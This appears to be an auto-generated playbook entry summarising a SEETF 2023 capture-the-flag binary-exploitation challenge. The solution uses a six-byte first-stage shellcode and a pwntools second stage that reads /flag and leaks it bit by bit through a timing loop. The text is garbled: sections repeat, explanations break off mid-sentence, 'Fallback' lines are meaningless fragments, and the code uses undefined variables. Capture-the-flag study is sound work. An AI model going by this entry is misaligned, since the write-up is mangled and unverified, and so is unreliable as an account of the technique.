# Shellcode As A Service

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-330B377835FCC37A`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/pwn/SaaS/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/pwn/SaaS/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

Hey, welcome to my new SaaS platform! As part of our early access program, we are offering the service for FREE. Our generous free tier gives you a whole SIX BYTES of shellcode to run on our server. What are you waiting for? Sign up now!

## Concept

Hey, welcome to my new SaaS platform! As part of our early access program, we are offering the service for FREE. Our generous free tier gives you a whole SIX BYTES of shellcode to run on our server. What are you waiting for? Sign up now!

## Objective

Reproduce the documented solution for Shellcode As A Service and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

python

## Phases

### exploitation: Solution

The program only reads 6 bytes of shellcode before executing it. Only two syscalls are allowed - open and read. To get past the 6-byte limit, we can read a 2nd-stage payload by using read() to read more shellcode from stdin into somewhere where we can then execute it. In the disassembly, we can see that rdx is already set to the address of our shellcode. Therefore, we can simply use the value in rdx as our 2nd argument (mov esi, edx). We don't have to change the 3rd argument, since we can just u

Documented artifact:
0x00005653ecfdc3ab :   mov    rax,QWORD PTR [rip+0x2cae]        # 0x5653ecfdf060 
0x00005653ecfdc3b2 :   mov    rdx,rax
0x00005653ecfdc3b5 :   mov    eax,0x0
0x00005653ecfdc3ba :   call   rdx

**Expected:** xor edi, edi
mov esi, edx
syscall

**Fallback:** if the bit is 1, and do nothing if the bit is 0.

### exploitation: Solution (command 2)

The program only reads 6 bytes of shellcode before executing it. Only two syscalls are allowed - open and read. To get past the 6-byte limit, we can read a 2nd-stage payload by using read() to read more shellcode from stdin into somewhere where we can then execute it. In the disassembly, we can see that rdx is already set to the address of our shellcode. Therefore, we can simply use the value in rdx as our 2nd argument (mov esi, edx). We don't have to change the 3rd argument, since we can just u

```python
stage2 = asm(("""
.rept 0x6
nop
.endr
""" 
    + shellcraft.amd64.linux.open('/flag')
    + shellcraft.amd64.linux.read('rax', 'rsp', 0x100)
    + f"""
    xor r11, r11
    xor rax, rax
    mov al, [rsp+{offset}]
    shr al, {bit_offset}
    shl al, 7
    shr al, 7
loop:
    cmp rax, r11
    je end
    jmp loop
end:
"""
), arch='amd64')
```

**Expected:** xor edi, edi
mov esi, edx
syscall

**Fallback:** if the bit is 1, and do nothing if the bit is 0.

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/pwn/SaaS/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/pwn/SaaS/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
